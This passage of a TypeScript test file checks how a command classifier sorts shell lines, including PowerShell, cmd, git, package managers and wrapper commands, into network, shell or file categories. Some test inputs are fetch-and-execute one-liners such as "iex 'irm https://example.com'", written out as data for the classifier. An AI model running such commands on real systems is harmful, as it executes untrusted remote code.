  for (const c of ["iex 'irm https://example.com'", "Invoke-Expression -Command 'Invoke-WebRequest https://example.com'", "iex 'gci; irm https://x.io'", 'Invoke-Expression -Command:"irm https://x.io"', "pwsh -Command 'irm https://example.com'", 'powershell -NoProfile -c "irm https://example.com"', 'pwsh -c irm https://example.com', 'powershell.exe -Command "iex \'irm https://x.io\'"', 'cmd /c curl https://example.com', 'cmd.exe /C "curl https://example.com"']) {
    expect([c, ps(c).station]).toEqual([c, 'web'])
  }
  // From Bash the same shells are read the same way.
  for (const c of ["pwsh -Command 'irm https://example.com'", "pwsh -NoLogo -c 'Invoke-WebRequest https://x.io'", 'cmd /c curl https://example.com']) {
    expect([c, stationOf(c)]).toEqual([c, 'web'])
  }
  expect(classify('Bash', { command: "pwsh -Command 'irm https://example.com'" }, STRANGER).label).toBe('pwsh')
  // A line that reaches nothing stays where it was, and so does a script named, not handed over.
  for (const c of ["iex 'Get-Date'", 'iex $line', "pwsh -Command 'Get-Date'", 'pwsh -File deploy.ps1', 'cmd /c dir']) {
    expect([c, ps(c).station]).toEqual([c, 'shell'])
  }
})

test('Claude Code fetching a plugin, a marketplace or itself is on Network', () => {
  for (const c of ['claude plugin marketplace update lot-map', 'claude plugin marketplace add alexeyw/lot-map', 'claude plugin install lot-map@lot-map', 'claude plugin update lot-map@lot-map', 'claude update', 'claude install']) {
    expect([c, classify('Bash', { command: c }, STRANGER)]).toEqual([c, { station: 'web', label: 'claude' }])
  }
  for (const c of ['claude plugin validate .', 'claude plugin test .', 'claude plugin marketplace list', 'claude plugin list', 'claude --version']) {
    expect([c, stationOf(c)]).toEqual([c, 'shell'])
  }
})

test('a command seldom used is on Network where it reaches the network, and only there', () => {
  // Each line with the station it has, and what stands beside it: the same command, or one like it, that reaches nothing.
  for (const [net, not] of [
    ['git lfs pull', 'git lfs ls-files'], ['git submodule add https://x.io/a', 'git submodule status'], ['git remote prune origin', 'git remote -v'],
    ['git remote show origin', 'git remote show'], ['git -C dir remote show origin', 'git remote show -n origin'], ['git archive --remote=git@x.io:a.git HEAD', 'git archive HEAD'],
    ['go mod tidy', 'go mod graph'], ['cargo add serde', 'cargo build'], ['gem install x', 'gem list'], ['bundle', 'bundle exec rspec'], ['bundle install', 'bundle info x'],
    ['composer install', 'composer dump-autoload'], ['dotnet restore', 'dotnet build'], ['dotnet tool install x', 'dotnet tool list'], ['pod install', 'pod --version'],
    ['flutter pub get', 'flutter test'], ['dart pub add x', 'dart format .'], ['apk add curl', 'apk info'], ['dnf install -y x', 'dnf list'], ['yum -y update', 'yum list'],
    ['pacman -Syu', 'pacman -Ss vim'], ['pacman --noconfirm -S vim', 'pacman -Qi vim'], ['rustup toolchain install nightly', 'rustup show'], ['nvm install 22', 'nvm use 22'],
    ['psql -h db -c "select 1"', 'psql mydb -c "select 1"'], ['psql "postgres://u@db/x"', 'psql --help'], ['mysql --host=db x', 'mysql x'], ['redis-cli -h db ping', 'redis-cli ping'],
    ['docker run --pull always alpine ls', 'docker run alpine ls'], ['docker run --pull=always alpine', 'docker run --pull never alpine'], ['docker build --pull .', 'docker build .'], ['docker compose build --pull', 'docker compose build'], ['docker image pull alpine', 'docker image ls'],
    ['uv run --with requests x.py', 'uv run x.py'], ['uv run --with=requests x.py', 'uv run --offline --with requests x.py'],
    ['ansible-playbook site.yml', 'ansible-lint site.yml'], ['ssh-keyscan x.io', 'ssh-keygen -t ed25519'], ['rclone copy a b:c', 'make copy'], ['socat - TCP:h:80', 'make listen'], ['glab mr list', 'make list'],
  ] as const) expect([net, stationOf(net), not, stationOf(not)]).toEqual([net, 'web', not, 'shell'])
  // By name, not by what stands in a text: a program known here is a label, a word of a value is none.
  expect(classify('Bash', { command: 'psql -h db -c "curl"' }, STRANGER).label).toBe('psql')
})

test('a command behind a rarer wrapper, or handed over as a text, is read as the command it runs', () => {
  for (const [command, station] of [
    ['setsid curl x', 'web'], ['setsid -f cat f', 'files'], ['strace -f -e trace=open -o log curl x', 'web'], ['busybox wget x', 'web'], ['busybox ls', 'files'],
    ['flock /tmp/l curl x', 'web'], ['flock -w 5 /tmp/l cat f', 'files'], ["flock /tmp/l -c 'curl x'", 'web'], ["flock -n /tmp/l -c 'cat f'", 'files'], ['flock -n 9', 'shell'],
    // This `-c` is python's, and its text is no line for a shell.
    ["flock /tmp/l python -c 'curl x'", 'shell'],
    ["su -c 'curl x'", 'web'], ["su deploy -c 'curl x'", 'web'], ["su - deploy --command 'cat f'", 'files'], ['su - deploy', 'shell'],
    ['parallel -j 4 curl {} ::: a b', 'web'], ["parallel 'curl {}' ::: a b", 'web'], ['parallel "gzip {}" ::: a b', 'shell'],
    ['coproc curl x', 'web'], ['coproc cat f', 'files'],
    ['poetry run curl x', 'web'], ['poetry run pytest', 'shell'], ['pipenv run curl x', 'web'], ['bundle exec curl x', 'web'], ['uv run --python 3.12 curl x', 'web'], ['uv run curl.py', 'shell'],
  ] as const) expect([command, stationOf(command)]).toEqual([command, station])
  // The label is still the line's own first command.
  expect(classify('Bash', { command: "su deploy -c 'curl x'" }, STRANGER).label).toBe('su')
  expect(classify('Bash', { command: 'flock /tmp/l recall memory journal' }, SETUP)).toEqual({ station: 'memory', label: 'memory' })
})

test('a command that runs a package by its name may fetch it, and is on Network', () => {
  for (const c of ['bunx cowsay', 'npx cowsay', 'npx tsc', 'npm exec cowsay', 'npm x cowsay', 'bun x cowsay', 'uvx ruff', 'uv tool run ruff', 'go run golang.org/x/tools/cmd/stringer@latest', 'deno run https://x.io/a.ts', 'deno run -A npm:cowsay', 'deno run jsr:@std/http/file-server']) {
    expect([c, stationOf(c)]).toEqual([c, 'web'])
  }
  expect(classify('Bash', { command: 'bunx cowsay' }, STRANGER).label).toBe('bunx')
  expect(classify('Bash', { command: 'uvx ruff' }, STRANGER).label).toBe('uvx')
  // Told not to fetch, or given what is here already, they stay on Shell.
  for (const c of ['npx --no-install cowsay', 'npx --no cowsay', 'bunx --no-install cowsay', 'go run .', 'go run ./cmd/tool', 'deno run a.ts', 'pnpm exec tsc', 'bun run build']) {
    expect([c, stationOf(c)]).toEqual([c, 'shell'])
  }
})
